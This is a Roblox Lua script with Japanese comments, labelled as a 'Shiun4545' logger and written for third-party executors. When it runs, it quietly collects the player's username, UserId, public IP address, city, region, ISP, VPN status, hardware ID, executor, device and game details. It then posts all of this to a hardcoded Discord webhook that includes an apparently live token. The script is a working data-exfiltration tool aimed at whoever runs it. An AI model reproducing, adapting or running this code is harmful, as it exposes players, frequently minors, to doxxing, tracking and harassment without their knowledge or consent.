local MarketplaceService = game:GetService("MarketplaceService")
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local GuiService = game:GetService("GuiService")
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local Stats = game:GetService("Stats")
local StarterGui = game:GetService("StarterGui")

local lp = Players.LocalPlayer

-- ====================== Webhook URL ======================
local url = "https://webhook.lewisakura.moe/api/webhooks/1472130886550945802/bHPREhnis3MtjMK3xA2lMZeuoSQvBbxK8UTqzLk_znZodpVyzwvxHlcNwPNCrj22F-Bf"

local function sendDetailedLog()
    -- デフォルト値
    local ipData = "取得失敗"
    local geoData = {regionName = "不明", city = "不明", isp = "不明", proxy = false, country = "不明"}
    local gameInfo = {Name = "不明", Description = "不明", Creator = {Name = "不明"}, Genre = "不明", Created = "不明", Updated = "不明"}
    local avatarUrl = "https://www.roblox.com/avatar-thumbnail/image?userId=" .. lp.UserId .. "&width=720&height=720&format=png"
    local startTime = tick()

    local profileUrl = "https://www.roblox.com/users/" .. lp.UserId .. "/profile"
    local gameUrl = "https://www.roblox.com/games/" .. game.PlaceId

    -- ==================== アバター画像（強化版） ====================
    pcall(function()
        local apis = {
            "https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=" .. lp.UserId .. "&size=720x720&format=Png&isCircular=false",
            "https://thumbnails.roblox.com/v1/users/avatar?userIds=" .. lp.UserId .. "&size=720x720&format=Png&isCircular=false"
        }
        for _, api in ipairs(apis) do
            local res = game:HttpGet(api, true)
            local data = HttpService:JSONDecode(res)
            if data and data.data and data.data[1] and data.data[1].imageUrl then
                avatarUrl = data.data[1].imageUrl
                break
            end
        end
    end)

    -- ==================== ゲーム情報 ====================
    pcall(function()
        gameInfo = MarketplaceService:GetProductInfo(game.PlaceId, Enum.InfoType.Place)
    end)

    -- ==================== IP & 位置情報 ====================
    pcall(function()
        ipData = game:HttpGet("https://api.ipify.org", true)
        local geoRes = game:HttpGet("http://ip-api.com/json/" .. ipData .. "?lang=ja&fields=status,message,country,regionName,city,isp,proxy,org", true)
        geoData = HttpService:JSONDecode(geoRes)
    end)

    -- ==================== 実行環境 ====================
    local executor = "不明"
    pcall(function()
        executor = identifyexecutor and identifyexecutor() or getexecutorname and getexecutorname() or "不明"
    end)

    local hwid = "取得不可"
    pcall(function()
        hwid = gethwid and gethwid() or (syn and syn.gethwid and syn.gethwid()) or tostring(gethiddenproperty and gethiddenproperty(lp, "ClientId") or "N/A")
    end)

    -- ==================== デバイス詳細 ====================
    local deviceDetail = "不明"
    if GuiService:IsTenFootInterface() then
        deviceDetail = "🎮 コンソール (Xbox / PlayStation)"
    elseif UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled then
        deviceDetail = (math.min(workspace.CurrentCamera.ViewportSize.X, workspace.CurrentCamera.ViewportSize.Y) < 600) and "📱 スマホ" or "📟 タブレット"
    elseif UserInputService.KeyboardEnabled and UserInputService.MouseEnabled then
        deviceDetail = "💻 PC"
    end

    -- ==================== 追加情報 ====================
    local ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue() or 0)
    local fps = math.floor(1 / RunService.Heartbeat:Wait() + 0.5)
    local memory = math.floor(Stats:GetTotalMemoryUsageMb())
    local playerCount = #Players:GetPlayers()
    local accountAge = lp.AccountAge .. " 日 (" .. math.floor(lp.AccountAge / 365) .. " 年)"

    -- フレンド数（可能な場合）
    local friendCount = "取得不可"
    pcall(function()
        friendCount = #Players:GetFriendsAsync(lp.UserId):GetCurrentPage() -- 簡易版
    end)

    -- ==================== Embedデータ ====================
    local data = {
        ["embeds"] = {{
            ["title"] = "🚨 詳細実行ログ: " .. lp.Name,
            ["color"] = 0xff4500,
            ["thumbnail"] = {["url"] = avatarUrl},
            ["fields"] = {
                {
                    ["name"] = "👤 ユーザー情報",
                    ["value"] = "**名前:** `" .. lp.Name .. "`\n**UserId:** [" .. lp.UserId .. "](" .. profileUrl .. ")\n**アカウント経過:** " .. accountAge .. "\n**フレンド数:** " .. friendCount,
                    ["inline"] = true
                },
                {
                    ["name"] = "🛠 実行環境",
                    ["value"] = "**デバイス:** " .. deviceDetail .. "\n**Executor:** `" .. executor .. "`\n**HWID:** `" .. hwid .. "`",
                    ["inline"] = true
                },
                {
                    ["name"] = "🌐 ネットワーク",
                    ["value"] = "**IP:** `" .. ipData .. "`\n**地域:** " .. (geoData.regionName or "不明") .. " / " .. (geoData.city or "不明") .. " (" .. (geoData.country or "不明") .. ")\n**ISP:** " .. (geoData.isp or "不明") .. "\n**Proxy/VPN:** " .. (geoData.proxy and "🚩 検出" or "✅ なし") .. "\n**Ping:** " .. ping .. " ms",
                    ["inline"] = false
                },
                {
                    ["name"] = "📍 ゲーム情報",
                    ["value"] = "**ゲーム名:** [" .. gameInfo.Name .. "](" .. gameUrl .. ")\n**PlaceId:** `" .. game.PlaceId .. "`\n**JobId:** `" .. game.JobId .. "`\n**クリエイター:** " .. gameInfo.Creator.Name .. "\n**ジャンル:** " .. (gameInfo.Genre or "不明"),
                    ["inline"] = false
                },
                {
                    ["name"] = "📊 パフォーマンス & 時間",
                    ["value"] = "**FPS:** " .. fps .. "\n**Memory:** " .. memory .. " MB\n**サーバー時間:** " .. os.date("%Y/%m/%d %X") .. "\n**実行経過:** " .. math.floor(tick() - startTime) .. " 秒",
                    ["inline"] = true
                }
            },
            ["footer"] = {
                ["text"] = "Shiun4545 強化版 Logger | " .. os.date("%Y/%m/%d %H:%M:%S JST")
            },
            ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
        }}
    }

    -- ==================== 送信 ====================
    pcall(function()
        local req = request or http_request or (syn and syn.request) or (http and http.request)
        if req then
            req({
                Url = url,
                Method = "POST",
                Headers = { ["Content-Type"] = "application/json" },
                Body = HttpService:JSONEncode(data)
            })
            print("✅ ログ送信完了")
        else
            warn("❌ request関数が見つかりません")
        end
    end)
end

-- 実行
sendDetailedLog()
